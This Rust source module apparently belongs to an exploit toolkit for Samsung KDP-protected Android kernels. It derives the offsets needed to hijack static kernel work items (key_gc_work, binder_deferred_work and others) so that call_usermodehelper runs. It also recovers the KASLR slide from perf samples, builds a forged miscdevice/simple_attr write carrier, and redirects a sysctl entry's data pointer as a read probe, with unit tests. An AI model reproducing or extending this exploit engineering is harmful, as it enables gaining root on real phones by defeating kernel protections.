//! Samsung KDP stage facts: the kernel helper's work-function pointer form,
//! the `subprocess_info`/`completion` layouts, and the static work-item hosts
//! the stage hijacks.
//!
//! The block is emitted only when the image carries KDP (`kdp = 1`) and every
//! core fact derives. A missing symbol, BTF member or pointer form yields no
//! block, which disables the stage at profile load (fail closed); callers must
//! not substitute defaults. Non-KDP images never reach this module's output, so
//! their profiles stay byte-identical.

use std::collections::{BTreeMap, BTreeSet};

use crate::btf::Btf;
use crate::disasm;
use crate::kallsyms;

/// The compiled base the profile's image offsets are relative to: the native's
/// `KIMAGE_TEXT_BASE`. The profile carries the signed *delta* to the image's
/// real `_text`, so a future kernel with a different link base stays
/// representable in HOCON's signed numbers (an absolute arm64 VA does not fit
/// a JSON/HOCON integer on every reader).
pub const KIMAGE_TEXT_BASE: u64 = 0xffffffc0_8000_0000;

/// The static work-item hosts, in preference order. The name is the profile
/// key; the value is the kernel symbol whose storage the stage overwrites.
pub const HOSTS: &[(&str, &str)] = &[
    ("key_gc", "key_gc_work"),
    ("binder", "binder_deferred_work"),
    ("netstamp", "netstamp_work"),
    ("bio_dirty", "bio_dirty_work"),
];

/// Text symbols a perf sample can land on. One of them fixes the 2 MB slide:
/// the sampled IP minus the symbol's image offset is the runtime text base.
pub const SLIDE_SYMBOLS: &[(&str, &str)] = &[
    ("getpid", "__arm64_sys_getpid"),
    ("el0_svc_common", "el0_svc_common"),
    ("syscall_trace_enter", "syscall_trace_enter"),
    ("invoke_syscall", "invoke_syscall"),
    ("do_el0_svc", "do_el0_svc"),
    ("el0t_64_sync_handler", "el0t_64_sync_handler"),
];

/// The fields of a host the hijack overwrites, in emission order. `func` is
/// `work_struct.func`; the rest are `subprocess_info` fields (the work item is
/// the `subprocess_info` at offset 0).
const HOST_FIELDS: &[&str] = &[
    "func", "complete", "path", "argv", "envp", "wait", "init", "cleanup",
];

/// The pre-W1 runtime-slide leak selector
/// (docs/analysis/phys-slide-oracle-plan.md): `kind` picks the whole method
/// (trace event, raw-record parser and trigger) and `offset` is the image
/// offset from `_text` of the exposed call site.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum UmhLeakKind {
    KmemTimerCreate,
}

impl UmhLeakKind {
    pub fn name(self) -> &'static str {
        match self {
            Self::KmemTimerCreate => "kmem_timer_create",
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct UmhSlideLeak {
    pub kind: UmhLeakKind,
    /// Image offset from `_text` of the trace `call_site` pointer.
    pub offset: u64,
}

#[derive(Debug, Clone)]
pub struct UhmFacts {
    /// `_text - KIMAGE_TEXT_BASE`: the native adds this before the slide.
    pub text_base_delta: i64,
    /// The pre-W1 runtime-slide leak recipe. Present on every KDP document
    /// (the validator requires it); absent on the non-KDP `--umh` lab shape.
    pub slide_leak: Option<UmhSlideLeak>,
    /// Image offset of the pointer form the image's own
    /// `call_usermodehelper_setup` stores (plain symbol or `.cfi_jt` stub).
    pub exec_work: u64,
    /// `subprocess_info` field offsets from the image's BTF.
    pub subprocess_info: Vec<(&'static str, u32)>,
    /// `completion` offsets (`task_list` already resolved through the embedded
    /// `swait_queue_head`).
    pub completion: Vec<(&'static str, u32)>,
    /// `work_struct.func` offset.
    pub work_func: u32,
    /// Text symbols a perf sample can land on, as image offsets. The native
    /// recovers the 2 MB slide from a sampled IP and one of these.
    pub slide: Vec<(&'static str, u64)>,
    /// Where the layout came from: `btf` or the measured 5.10 template.
    pub layout_source: &'static str,
    pub hosts: Vec<UhmHost>,
    /// The miscdevice/simple_attr page carrier (the write vehicle the stage
    /// needs for the text `work.func`). Required: without it the stage cannot
    /// store a text pointer and the whole block is withheld.
    pub carrier: UhmCarrier,
    /// The delivery probe's read channel (docs/analysis/kdp-delivery-oracle-plan.md).
    /// Required: the stage must prove the reclaimed page before the insert.
    pub delivery: UhmDelivery,
}

/// The delivery probe's channel: a read-only `proc_dointvec` sysctl entry
/// whose `data` pointer the stage redirects at the candidate page. The read
/// then returns one inline 32-bit word from the page, and no kernel pointer
/// is taken from it (the probe's fail-safe property).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct UhmDelivery {
    /// Image offset of `&random_table[0].data` — the value write's target.
    pub entry_data: u64,
    /// Image offset of `sysctl_poolsize` — the pointer the entry is left at
    /// (the W1 scratch redirect happens at runtime; this is the validated
    /// symbol).
    pub value: u64,
}

/// The probe entry's validated shape. `/proc/sys/kernel/random/poolsize` is
/// `{ data = &sysctl_poolsize, maxlen = 4, mode = 0444, handler = proc_dointvec }`;
/// a table that does not match every predicate yields no delivery block, which
/// disables the stage (fail closed).
///
/// The channel is deliberately not a `kern_table` file entry such as
/// `ngroups_max`: `register_leaf_sysctl_tables()` copies the file entries of a
/// table that mixes files and child directories into a boot-time `kcalloc`
/// table (5.10/6.1 `fs/proc/proc_sysctl.c`), so a write to the static entry is
/// invisible to `/proc`. Measured on the diting (2026-12-12): the live
/// `ngroups_max` entry is a heap copy while the static entry redirect landed
/// and nothing read it. `random_table` is a pure-file leaf table (a child of
/// `kern_table` on 5.10; registered via `register_sysctl_init("kernel/random")`
/// on 6.1/6.6), so it is registered in place.
const DELIVERY_TABLE: &str = "random_table";
const DELIVERY_NAME: &str = "poolsize";
const DELIVERY_VALUE: &str = "sysctl_poolsize";
const DELIVERY_MAXLEN: u32 = 4;
const DELIVERY_MODE: u16 = 0o444;
/// The 5.10 `struct ctl_table` (no BTF): size, data, maxlen, mode, handler.
const CTL_TABLE_5_10: (u64, u64, u64, u64, u64) = (0x40, 0x8, 0x10, 0x14, 0x20);

/// The forged miscdevice/simple_attr carrier's per-image facts. Symbols are
/// image offsets in the image's own pointer form (the `.cfi_jt` stub when the
/// image has one, else the plain symbol); layouts come from the image's BTF or
/// the measured 5.10 template.
#[derive(Debug, Clone)]
pub struct UhmCarrier {
    pub misc_list: u64,
    /// `&uinput_misc.list` in the native is this symbol + the `list` offset.
    pub uinput_misc: u64,
    pub simple_attr_write: u64,
    pub simple_attr_read: u64,
    pub debugfs_u64_set: u64,
    pub debugfs_u64_get: u64,
    pub default_llseek: u64,
    /// `miscdevice` fields: minor, fops, list.
    pub miscdevice: Vec<(&'static str, u32)>,
    /// `simple_attr` fields: set, data, fmt, mutex.
    pub simple_attr: Vec<(&'static str, u32)>,
    /// `file_operations` fields: owner, llseek, read, write.
    pub file_operations: Vec<(&'static str, u32)>,
    /// `btf` or `5.10-template`.
    pub layout_source: &'static str,
}

/// The measured 5.10 layout for the carrier structures (the diting QEMU gate,
/// `external/port/kdp-carrier-qemu/`, exercised every field).
pub fn carrier_layout_5_10() -> (
    Vec<(&'static str, u32)>,
    Vec<(&'static str, u32)>,
    Vec<(&'static str, u32)>,
) {
    (
        vec![("minor", 0x00), ("fops", 0x10), ("list", 0x18)],
        vec![
            ("set", 0x08),
            ("data", 0x40),
            ("fmt", 0x48),
            ("mutex", 0x50),
        ],
        vec![
            ("owner", 0x00),
            ("llseek", 0x08),
            ("read", 0x10),
            ("write", 0x18),
        ],
    )
}

#[derive(Debug, Clone)]
pub struct UhmHost {
    pub name: &'static str,
    /// Image offset of the host work item.
    pub symbol: u64,
    /// Original qwords the hijack overwrites, as image offsets. Zero is
    /// emitted as zero. Fields whose original is neither zero nor an image
    /// pointer are omitted: the page-free route cannot rewrite them.
    pub original: Vec<(&'static str, u64)>,
    /// True when every overwritten field's original is restorable.
    pub restorable: bool,
}

fn field(btf: &Btf, structure: &str, name: &str) -> Option<u32> {
    btf.field(structure, name)
}

/// The carrier's symbols in the image's own pointer form: the `.cfi_jt` stub
/// when the image has one for the function (Android 5.10 CFI), else the plain
/// symbol (6.x KCFI). The stage gate proved the plain form fails the 5.10
/// image's check and the stub is what the image itself stores.
fn carrier_pointer(
    base: u64,
    symbols: &BTreeMap<String, BTreeSet<u64>>,
    name: &str,
) -> Option<u64> {
    let plain = kallsyms::unique(symbols, name)?;
    let chosen = kallsyms::unique(symbols, &format!("{name}.cfi_jt")).unwrap_or(plain);
    chosen.checked_sub(base)
}

/// Derive the miscdevice/simple_attr carrier facts. A missing symbol, BTF
/// member or layout withholds the whole `umh` block (the stage cannot store a
/// text pointer without the carrier).
fn carrier_facts(
    base: u64,
    symbols: &BTreeMap<String, BTreeSet<u64>>,
    btf: Option<&Btf>,
) -> Option<UhmCarrier> {
    let misc_list = kallsyms::unique(symbols, "misc_list")?.checked_sub(base)?;
    let uinput_misc = kallsyms::unique(symbols, "uinput_misc")?.checked_sub(base)?;
    let (miscdevice, simple_attr, file_operations, layout_source) = match btf {
        Some(btf) => (
            vec![
                ("minor", field(btf, "miscdevice", "minor")?),
                ("fops", field(btf, "miscdevice", "fops")?),
                ("list", field(btf, "miscdevice", "list")?),
            ],
            vec![
                ("set", field(btf, "simple_attr", "set")?),
                ("data", field(btf, "simple_attr", "data")?),
                ("fmt", field(btf, "simple_attr", "fmt")?),
                ("mutex", field(btf, "simple_attr", "mutex")?),
            ],
            vec![
                ("owner", field(btf, "file_operations", "owner")?),
                ("llseek", field(btf, "file_operations", "llseek")?),
                ("read", field(btf, "file_operations", "read")?),
                ("write", field(btf, "file_operations", "write")?),
            ],
            "btf",
        ),
        None => {
            let (miscdevice, simple_attr, file_operations) = carrier_layout_5_10();
            (miscdevice, simple_attr, file_operations, "5.10-template")
        }
    };
    Some(UhmCarrier {
        misc_list,
        uinput_misc,
        simple_attr_write: carrier_pointer(base, symbols, "simple_attr_write")?,
        simple_attr_read: carrier_pointer(base, symbols, "simple_attr_read")?,
        debugfs_u64_set: carrier_pointer(base, symbols, "debugfs_u64_set")?,
        debugfs_u64_get: carrier_pointer(base, symbols, "debugfs_u64_get")?,
        default_llseek: carrier_pointer(base, symbols, "default_llseek")?,
        miscdevice,
        simple_attr,
        file_operations,
        layout_source,
    })
}

fn read_u64(kernel: &[u8], at: usize) -> Option<u64> {
    let bytes = kernel.get(at..at.checked_add(8)?)?;
    Some(u64::from_le_bytes(bytes.try_into().ok()?))
}

fn read_u32(kernel: &[u8], at: usize) -> Option<u32> {
    let bytes = kernel.get(at..at.checked_add(4)?)?;
    Some(u32::from_le_bytes(bytes.try_into().ok()?))
}

fn read_u16(kernel: &[u8], at: usize) -> Option<u16> {
    let bytes = kernel.get(at..at.checked_add(2)?)?;
    Some(u16::from_le_bytes(bytes.try_into().ok()?))
}

fn read_cstr(kernel: &[u8], at: usize) -> Option<&str> {
    let rest = kernel.get(at..)?;
    let end = rest.iter().position(|byte| *byte == 0)?;
    std::str::from_utf8(&rest[..end]).ok()
}

/// Derive the delivery probe's sysctl entry. The `random_table` walk uses the
/// image's BTF layout when present and the measured 5.10 layout otherwise (the
/// diting's own table validates with it). Every predicate must match; the
/// caller withholds the whole `umh` block otherwise.
fn delivery_facts(
    kernel: &[u8],
    base: u64,
    symbols: &BTreeMap<String, BTreeSet<u64>>,
    btf: Option<&Btf>,
) -> Option<UhmDelivery> {
    const CTL_TABLE_MAX: usize = 256;
    let table_va = kallsyms::unique(symbols, DELIVERY_TABLE)?;
    let value_va = kallsyms::unique(symbols, DELIVERY_VALUE)?;
    let value = value_va.checked_sub(base)?;
    let (stride, data_off, maxlen_off, mode_off, handler_off) = match btf {
        Some(btf) => (
            u64::from(btf.size("ctl_table")?),
            u64::from(field(btf, "ctl_table", "data")?),
            u64::from(field(btf, "ctl_table", "maxlen")?),
            u64::from(field(btf, "ctl_table", "mode")?),
            u64::from(field(btf, "ctl_table", "proc_handler")?),
        ),
        None => CTL_TABLE_5_10,
    };
    let stride = usize::try_from(stride).ok()?;
    if !(0x20..=0x100).contains(&stride) {
        return None;
    }
    let handler_is_dointvec = |offset: u64| {
        ["proc_dointvec", "proc_dointvec.cfi_jt"]
            .iter()
            .filter_map(|name| kallsyms::unique(symbols, name))
            .filter_map(|va| va.checked_sub(base))
            .any(|candidate| candidate == offset)
    };
    let table = usize::try_from(table_va.checked_sub(base)?).ok()?;
    for index in 0..CTL_TABLE_MAX {
        let entry = table.checked_add(index.checked_mul(stride)?)?;
        let entry_end = entry.checked_add(stride)?;
        if entry_end > kernel.len() {
            return None;
        }
        let procname = read_u64(kernel, entry)?;
        if procname == 0 {
            /* The zero entry terminates the table; nothing after it is part of
             * it, so a miss up to here is a genuine failure. */
            return None;
        }
        let data = read_u64(kernel, entry.checked_add(data_off as usize)?)?;
        let maxlen = read_u32(kernel, entry.checked_add(maxlen_off as usize)?)?;
        let mode = read_u16(kernel, entry.checked_add(mode_off as usize)?)?;
        let handler = read_u64(kernel, entry.checked_add(handler_off as usize)?)?;
        let name_at = usize::try_from(procname.checked_sub(base)?).ok()?;
        if data.checked_sub(base) != Some(value) || maxlen != DELIVERY_MAXLEN || mode != DELIVERY_MODE
        {
            continue;
        }
        if read_cstr(kernel, name_at)? != DELIVERY_NAME {
            continue;
        }
        if !handler_is_dointvec(handler.checked_sub(base)?) {
            continue;
        }
        return Some(UhmDelivery {
            entry_data: u64::try_from(entry.checked_add(data_off as usize)?).ok()?,
            value,
        });
    }
    None
}

/// A fixed layout for an image whose BTF is absent. The 5.10 shape is
/// measured: the diting's own `call_usermodehelper_setup` stores
/// `work.func` at 0x18 and `path`/`argv` at 0x38/0x40, which is the 0x70
/// `subprocess_info` (complete 0x30). Only used for the diting stage-only
/// gate, never for a KDP target (those must have BTF).
pub struct UhmLayout {
    pub subprocess_info: Vec<(&'static str, u32)>,
    pub completion: Vec<(&'static str, u32)>,
    pub work_func: u32,
}

pub fn layout_5_10() -> UhmLayout {
    UhmLayout {
        subprocess_info: vec![
            ("work", 0x00),
            ("complete", 0x30),
            ("path", 0x38),
            ("argv", 0x40),
            ("envp", 0x48),
            ("wait", 0x50),
            ("init", 0x58),
            ("cleanup", 0x60),
            ("data", 0x68),
        ],
        completion: vec![("done", 0x00), ("wait", 0x08), ("task_list", 0x10)],
        work_func: 0x18,
    }
}

/// Derive the stage facts from the image. `base` is the link-time `_text`;
/// `symbols` is the full recovered kallsyms; `btf` is the image's own BTF.
/// `layout_fallback` supplies a measured family layout only when the image
/// carries no BTF (the 5.10 test gate); a KDP target must supply BTF.
pub fn derive(
    kernel: &[u8],
    base: u64,
    symbols: &BTreeMap<String, BTreeSet<u64>>,
    btf: Option<&Btf>,
    layout_fallback: Option<&UhmLayout>,
) -> Option<UhmFacts> {
    let (subprocess_info, completion, work_func, layout_source) = match (btf, layout_fallback) {
        (Some(btf), _) => {
            /* The work item must be the object's first member: the workqueue
             * hands `_exec_work` the work_struct, and `_exec_work` reads it as
             * a subprocess_info. A layout where it is not at 0 is not this
             * design. */
            if field(btf, "subprocess_info", "work")? != 0 {
                return None;
            }
            let mut subprocess_info = Vec::new();
            for name in [
                "work", "complete", "path", "argv", "envp", "wait", "init", "cleanup", "data",
            ] {
                subprocess_info.push((name, field(btf, "subprocess_info", name)?));
            }
            let done = field(btf, "completion", "done")?;
            let wait = field(btf, "completion", "wait")?;
            let task_list = wait.checked_add(field(btf, "swait_queue_head", "task_list")?)?;
            (
                subprocess_info,
                vec![("done", done), ("wait", wait), ("task_list", task_list)],
                field(btf, "work_struct", "func")?,
                "btf",
            )
        }
        (None, Some(layout)) => (
            layout.subprocess_info.clone(),
            layout.completion.clone(),
            layout.work_func,
            "5.10-template",
        ),
        (None, None) => return None,
    };

    let setup = kallsyms::unique(symbols, "call_usermodehelper_setup")?;
    let setup_start = setup.checked_sub(base)? as usize;
    if setup_start >= kernel.len() {
        return None;
    }
    let stop = setup_start.saturating_add(0x400).min(kernel.len());
    let lines = disasm::disassemble_range(kernel, setup_start, stop).ok()?;
    /* The stored form is the image's own: on 5.10 the setup stores the
     * `.cfi_jt` stub, on the sampled 6.1/6.12 builds the plain symbol. Both
     * are tried against the setup's disassembly, so a future image that has a
     * stub but stores the plain symbol still resolves. */
    let candidates = [
        kallsyms::unique(symbols, "call_usermodehelper_exec_work.cfi_jt"),
        kallsyms::unique(symbols, "call_usermodehelper_exec_work"),
    ];
    let exec_work = candidates
        .into_iter()
        .flatten()
        .find_map(|candidate| {
            let offset = candidate.checked_sub(base)?;
            (offset < kernel.len() as u64
                && disasm::materialized_any_register(&lines, offset))
            .then_some(offset)
        })?;

    /* At least one text symbol a perf sample can land on; without it the
     * native cannot recover the slide and the stage is disabled. */
    let slide: Vec<(&'static str, u64)> = SLIDE_SYMBOLS
        .iter()
        .filter_map(|(key, name)| {
            kallsyms::unique(symbols, name)
                .and_then(|va| va.checked_sub(base))
                .map(|offset| (*key, offset))
        })
        .collect();
    if slide.is_empty() {
        return None;
    }

    let sp_size = subprocess_info
        .iter()
        .map(|(_, offset)| *offset)
        .max()
        .unwrap_or(0) as usize
        + 8;
    let mut hosts = Vec::new();
    for (name, symbol_name) in HOSTS {
        let Some(link) = kallsyms::unique(symbols, symbol_name) else {
            continue;
        };
        let Some(offset) = link.checked_sub(base) else {
            continue;
        };
        let offset = offset as usize;
        if offset.saturating_add(sp_size) > kernel.len() {
            continue;
        }
        let mut original = Vec::new();
        let mut restorable = true;
        for field_name in HOST_FIELDS {
            let field_offset = if *field_name == "func" {
                work_func
            } else {
                subprocess_info
                    .iter()
                    .find(|(candidate, _)| candidate == field_name)
                    .map(|(_, value)| *value)?
            };
            let at = offset + field_offset as usize;
            if at.saturating_add(8) > kernel.len() {
                restorable = false;
                continue;
            }
            let value = u64::from_le_bytes(kernel[at..at + 8].try_into().ok()?);
            if value == 0 {
                original.push((*field_name, 0));
            } else if value >= base && value - base < kernel.len() as u64 {
                /* A link-time pointer into the image: the native rewrites it
                 * as text_base + offset + slide. */
                original.push((*field_name, value - base));
            } else {
                /* A small integer or a pointer outside the image: the
                 * page-free route cannot restore it. */
                restorable = false;
            }
        }
        hosts.push(UhmHost {
            name,
            symbol: offset as u64,
            original,
            restorable,
        });
    }
    if hosts.is_empty() {
        return None;
    }

    /* The carrier is required: the host's text `work.func` cannot be stored
     * through the page-free route (plan §9), and a profile without the carrier
     * facts must keep the stage disabled. */
    let carrier = carrier_facts(base, symbols, btf)?;
    /* The delivery probe is required too: without a validated read channel the
     * stage cannot prove the page before the insert and would run the unsafe
     * shape (docs/analysis/kdp-delivery-oracle-plan.md §5.3). */
    let delivery = delivery_facts(kernel, base, symbols, btf)?;

    Some(UhmFacts {
        text_base_delta: (base as i64).wrapping_sub(KIMAGE_TEXT_BASE as i64),
        slide_leak: None,
        exec_work,
        subprocess_info,
        completion,
        work_func,
        slide,
        layout_source,
        hosts,
        carrier,
        delivery,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn the_delivery_entry_is_validated_and_selected() {
        use std::collections::{BTreeMap, BTreeSet};

        let base = KIMAGE_TEXT_BASE;
        let (table_off, value_off, name_off, handler_off) = (0x1000usize, 0x2000usize, 0x3000usize, 0x4000usize);
        let mut kernel = vec![0u8; 0x6000];
        kernel[name_off..name_off + 9].copy_from_slice(b"poolsize\0");
        let put = |kernel: &mut [u8], at: usize, bytes: &[u8]| {
            kernel[at..at + bytes.len()].copy_from_slice(bytes)
        };
        let entry = table_off;
        put(&mut kernel, entry, &(base + name_off as u64).to_le_bytes());
        put(&mut kernel, entry + 8, &(base + value_off as u64).to_le_bytes());
        put(&mut kernel, entry + 0x10, &4u32.to_le_bytes());
        put(&mut kernel, entry + 0x14, &0o444u16.to_le_bytes());
        put(&mut kernel, entry + 0x20, &(base + handler_off as u64).to_le_bytes());
        let mut symbols: BTreeMap<String, BTreeSet<u64>> = BTreeMap::new();
        for (name, offset) in [
            ("random_table", table_off),
            ("sysctl_poolsize", value_off),
            ("proc_dointvec", handler_off),
        ] {
            symbols.insert(name.to_string(), BTreeSet::from([base + offset as u64]));
        }
        let delivery = delivery_facts(&kernel, base, &symbols, None).expect("entry");
        assert_eq!(
            delivery,
            UhmDelivery {
                entry_data: (entry + 8) as u64,
                value: value_off as u64,
            }
        );

        /* A writable entry (0644) is not the channel the probe needs. */
        put(&mut kernel, entry + 0x14, &0o644u16.to_le_bytes());
        assert!(delivery_facts(&kernel, base, &symbols, None).is_none());
        put(&mut kernel, entry + 0x14, &0o444u16.to_le_bytes());

        /* A handler that is not proc_dointvec is refused, not guessed. */
        put(&mut kernel, entry + 0x20, &(base + 0x5000).to_le_bytes());
        assert!(delivery_facts(&kernel, base, &symbols, None).is_none());
    }

    #[test]
    fn the_delta_is_signed_and_exact() {
        assert_eq!(
            (KIMAGE_TEXT_BASE as i64).wrapping_sub(KIMAGE_TEXT_BASE as i64),
            0
        );
        let lower = 0xffffffc0_0800_0000u64;
        assert_eq!(
            (lower as i64).wrapping_sub(KIMAGE_TEXT_BASE as i64),
            -0x7800_0000
        );
    }

    #[test]
    fn host_field_order_starts_with_func() {
        assert_eq!(HOST_FIELDS[0], "func");
        assert_eq!(HOST_FIELDS.len(), 8);
    }

    #[test]
    fn the_5_10_template_is_the_measured_0x70_shape() {
        let layout = layout_5_10();
        let field = |name: &str| {
            layout
                .subprocess_info
                .iter()
                .find(|(candidate, _)| *candidate == name)
                .map(|(_, offset)| *offset)
                .unwrap()
        };
        assert_eq!(field("work"), 0);
        assert_eq!(field("complete"), 0x30);
        assert_eq!(field("path"), 0x38);
        assert_eq!(field("argv"), 0x40);
        assert_eq!(field("cleanup"), 0x60);
        assert_eq!(layout.work_func, 0x18);
        assert_eq!(layout.completion[2], ("task_list", 0x10));
    }
}
